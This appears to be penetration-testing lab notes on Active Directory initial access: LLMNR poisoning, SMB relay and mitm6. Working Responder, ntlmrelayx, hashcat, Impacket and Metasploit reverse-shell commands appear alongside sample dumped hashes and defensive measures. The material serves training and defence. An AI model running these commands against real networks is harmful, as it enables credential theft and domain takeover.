# Initial Attack Vectors

Initial attack vectors are the entry points used to gain the first foothold in an Active Directory environment. These techniques exploit fundamental network protocols and misconfigurations.

## Table of Contents
- [LLMNR Poisoning](#llmnr-poisoning)
- [SMB Relay](#smb-relay)
- [MITM6](#mitm6)

---

## LLMNR Poisoning

### Overview
Link-Local Multicast Name Resolution (LLMNR) is a protocol that allows hosts to perform name resolution for hosts on the same local network when DNS fails. This creates an opportunity for attackers to intercept authentication attempts.

### How It Works

```
1. User types incorrect hostname (e.g., \\FLIE-SERVER instead of \\FILE-SERVER)
   ↓
2. DNS fails to resolve
   ↓
3. System falls back to LLMNR and broadcasts: "Who is FLIE-SERVER?"
   ↓
4. Attacker responds: "I am FLIE-SERVER, connect to me!"
   ↓
5. Victim sends authentication (username + NTLM hash)
   ↓
6. Attacker captures the hash
```

### Attack Setup

#### 1. Start Responder
```bash
sudo responder -I eth0 -dPv
```

**Flags:**
- `-I eth0` - Interface to listen on
- `-d` - Enable DHCP server
- `-P` - Enable HTTP proxy authentication
- `-v` - Verbose mode

#### 2. Wait for Authentication
When a user on the network makes a typo or accesses a non-existent share, Responder will capture the hash:

```
[SMB] NTLMv2-SSP Client   : IP-SPDR
[SMB] NTLMv2-SSP Username : MARVEL\peterparker
[SMB] NTLMv2-SSP Hash     : peterparker::MARVEL:524a567faff2231d:415ce0ebae6e1b...
```

#### 3. Crack the Hash
Save the hash to a file and crack it:

```bash
hashcat -m 5600 llmnr_hash.txt /usr/share/wordlists/rockyou.txt

# Result:
# PETERPARKER::SPIDERMAN:524a567faff2231d:415ce0e....:Password1
```

**Hash Mode Reference:**
- `-m 5600` - NetNTLMv2

### Defense
- Disable LLMNR via Group Policy
- Disable NBT-NS
- Implement network segmentation
- Monitor for Responder-like activity

---

## SMB Relay

### Overview
Instead of cracking captured hashes, SMB relay attacks forward the authentication to other systems. This is more powerful than LLMNR poisoning alone.

### Prerequisites
1. **SMB Signing must be disabled** on target (not enforced by default on workstations)
2. **Relayed user must be local admin** on the target machine

### Identifying Vulnerable Targets

#### Method 1: Using nmap
```bash
nmap --script=smb2-security-mode.nse -p445 IP-SPDR -Pn
```

**Look for:**
```
| smb2-security-mode:
| 3:1:1:
|_ Message signing enabled but not required  ← VULNERABLE
```

**Not vulnerable:**
```
|_ Message signing enabled and required  ← PROTECTED
```

#### Method 2: Using CrackMapExec
```bash
crackmapexec smb 192.168.1.0/24
```

**Output:**
```
SMB    IP-PNSH    445    PUNISHER      signing:False  ← VULNERABLE
SMB    IP-DC      445    HYDRA-DC      signing:True   ← PROTECTED
SMB    IP-SPDR    445    SPIDERMAN     signing:False  ← VULNERABLE
```

### Attack Execution

#### 1. Disable SMB and HTTP in Responder Config
Edit `/etc/responder/Responder.conf`:

```ini
[Responder Core]
SQL = On
SMB = Off      ← Change to Off
HTTP = Off     ← Change to Off
```

**Why?** We want Responder to listen but not respond - ntlmrelayx will handle the relay.

#### 2. Create Target List
Save vulnerable hosts to `targets.txt`:

```
IP-PNSH
IP-SPDR
```

#### 3. Start Responder
```bash
sudo responder -I eth0 -dPv
```

#### 4. Start ntlmrelayx

**Option A: Dump SAM Hashes**
```bash
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support --sam
```

**Option B: Interactive Shell**
```bash
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support -i
```

**Option C: SOCKS Proxy**
```bash
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support -socks
```

#### 5. Wait for Authentication Event
When a user (like fcastle) authenticates, ntlmrelayx will:
1. Capture the authentication
2. Relay it to targets in your list
3. Execute the chosen action

### Example: Dumping SAM Hashes

```bash
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support --sam
```

**Output:**
```
[*] Servers started, waiting for connections
[*] SMBD-Thread-4: Connection from MARVEL/FCASTLE@IP-PNSH
[*] Authenticating against smb://IP-SPDR as MARVEL/FCASTLE SUCCEED
[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Dumping SAM hashes
Administrator:500:aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
peterparker:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::
```

### Example: Interactive Shell

```bash
sudo python3 ntlmrelayx.py -tf targets.txt -smb2support -i
```

**Output:**
```
[*] Started interactive SMB client shell via TCP on 127.0.0.1:11000
```

**Connect to the shell:**
```bash
nc 127.0.0.1 11000

# Type 'help' for commands
# shares
# use C$
# ls
```

### Gaining Shell Access

Once you have credentials or hashes, use Impacket tools for shell access:

#### Using psexec (NOISY - writes to disk)
```bash
# With password
python3 psexec.py MARVEL/fcastle:'Password1'@IP-SPDR

# With hash
python3 psexec.py administrator@IP-SPDR -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

#### Using wmiexec (QUIETER - fileless)
```bash
python3 wmiexec.py MARVEL/fcastle:'Password1'@IP-SPDR
```

#### Using Metasploit
```bash
msfconsole
use exploit/windows/smb/psexec
set payload windows/x64/meterpreter/reverse_tcp
set RHOSTS IP-SPDR
set SMBUser fcastle
set SMBPass Password1
run
```

### OPSEC Considerations

| Tool | Noise Level | Why |
|------|-------------|-----|
| psexec.py | ❌ High | Writes executable to disk, creates service |
| wmiexec.py | ✅ Low | Fileless, uses WMI |
| smbexec.py | ❌ High | Creates service like psexec |

---

## MITM6

### Overview
MITM6 exploits IPv6 in Windows networks to gain domain-level access. It's more powerful than LLMNR poisoning because it can relay authentication to the Domain Controller via LDAPS.

### How It Works

```
Step 1: mitm6 advertises itself as IPv6 DNS
  Attacker sends ICMPv6 router advertisements
  ↓
  Windows machines accept it
  ↓
  Set attacker as DNS server for IPv6

Step 2: Victim looks for WPAD
  Machine reboots or user logs in
  ↓
  Windows asks DNS: "where is wpad.domain.local?"
  ↓
  Goes to attacker (DNS server)
  ↓
  Attacker replies "WPAD is at my IP"

Step 3: Victim sends credentials
  Connects to fake WPAD
  ↓
  Attacker requests authentication
  ↓
  Victim sends NTLM auth
  ↓
  ntlmrelayx captures it

Step 4: Relay to Domain Controller
  ntlmrelayx forwards auth to DC via LDAPS
  ↓
  DC authenticates the relayed credentials
  ↓
  Attacker gains LDAP access to DC

Step 5: Domain privilege escalation
  Create new domain computer account
  Set delegation rights
  Request Kerberos tickets
  → Potential domain compromise
```

### Prerequisites
1. **LDAPS must be enabled** on the Domain Controller (port 636)
2. Network must support **promiscuous mode** (for packet capture)
3. Best done on **host-only** or **bridged** network mode

### Check for LDAPS

```bash
nmap -p 636 IP-DC

# Port 636/tcp should be open
```

### Attack Setup

#### 1. Start ntlmrelayx
```bash
python3 ntlmrelayx.py -6 -t ldaps://IP-DC -wh fakewpad.marvel.local -l lootme -wa 1
```

**Flags:**
- `-6` - Enable IPv6 support
- `-t ldaps://IP-DC` - Target LDAPS on DC
- `-wh fakewpad.marvel.local` - Fake WPAD hostname
- `-l lootme` - Output directory for dumped data
- `-wa 1` - Escalate privileges automatically

#### 2. Start mitm6
```bash
sudo mitm6 -d marvel.local
```

#### 3. Trigger Authentication
Reboot a domain-joined machine or wait for a user to log in. mitm6 will:
1. Respond to IPv6 router solicitations
2. Become the DNS server
3. Direct WPAD requests to the attacker
4. Capture and relay NTLM authentication

### Attack Results

#### If Standard User Authenticates:
- Domain enumeration data saved to `lootme/` directory
- User and computer information
- Group memberships
- Trust relationships

#### If Admin/Privileged User Authenticates:
```
[*] Authenticating against ldaps://IP-DC as MARVEL/Administrator SUCCEED
[*] Enumerating relayed user's privileges
[*] Relayed user has ALL RIGHTS on the domain
[*] Attempting to create computer account
[*] Adding new computer with username: PCTEST$ and password: Sy93kDjw#2
[*] New computer added successfully
```

**What this gives you:**
- New domain computer account created
- Ability to request Kerberos tickets
- Potential path to DCSync attack
- Domain persistence mechanism

### Loot Directory Contents

After successful relay, check the `lootme/` directory:

```bash
ls -la lootme/

# You'll find:
domain_computers.html     # All domain computers
domain_users.html         # All domain users  
domain_groups.html        # Group memberships
domain_trusts.html        # Domain trusts
domain_policy.html        # Domain policies
```

### Network Mode Considerations

**NAT Mode:**
- Does NOT support promiscuous mode
- MITM6 will fail
- ❌ Not suitable for this attack

**Host-Only or Bridged Mode:**
- Supports promiscuous mode
- Full packet capture capability
- ✅ Required for MITM6

### Defense Against MITM6
1. Disable IPv6 if not needed
2. Enable LDAP signing and channel binding
3. Disable WPAD via Group Policy
4. Monitor for rogue IPv6 router advertisements
5. Use DHCP Guard on switches

---

## Comparison Table

| Attack | Target Protocol | Relay Target | Access Gained | User Action Required |
|--------|----------------|--------------|---------------|---------------------|
| **LLMNR Poisoning** | LLMNR/NBT-NS | N/A (capture only) | Password hash | Mistype hostname |
| **SMB Relay** | SMB | Workstations | Local admin shell | Access SMB share |
| **MITM6** | IPv6/WPAD | Domain Controller LDAPS | Domain-level access | Reboot or login |

---

## Best Practices

### During Assessment
1. Always get written authorization
2. Document all activities
3. Use test accounts when possible
4. Have rollback procedures ready
5. Coordinate timing with client

### Lab Practice
1. Create snapshots before testing
2. Practice detection methods
3. Understand defensive measures
4. Test in isolated environment
5. Verify techniques work before assessment

### Tool Usage
1. Keep tools updated
2. Understand what each flag does
3. Monitor for errors and failures
4. Have backup attack paths
5. Clean up after testing

---

## Next Steps

After gaining initial access:
- Proceed to [Post-Compromise Enumeration](02-post-compromise-enumeration.md)
- Understand [Tools and OPSEC](tools-and-opsec.md)
- Practice in the [Lab Setup](lab-setup.md)

---

[← Back to Main](README.md) | [Next: Post-Compromise Enumeration →](02-post-compromise-enumeration.md)
